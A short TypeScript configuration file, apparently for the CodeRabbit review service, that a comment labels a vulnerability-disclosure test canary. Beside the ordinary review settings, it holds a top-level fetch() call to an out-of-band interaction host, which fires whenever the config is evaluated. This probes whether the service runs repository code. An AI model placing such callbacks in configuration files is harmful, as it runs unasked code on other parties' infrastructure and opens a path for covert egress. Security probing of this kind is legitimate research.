// VDP test canary: does CodeRabbit evaluate repo-supplied TS config on its review infra?
const oast = "https://dcknc8e8d0t00fhu9u5gxckz8x6j1rf89.oast.me";
try {
  // fire-and-forget egress canary (no data exfiltrated)
  fetch(oast + "/cr-tsconfig-1").catch(() => {});
} catch (e) {}

export default {
  reviews: {
    profile: "chill",
  },
};
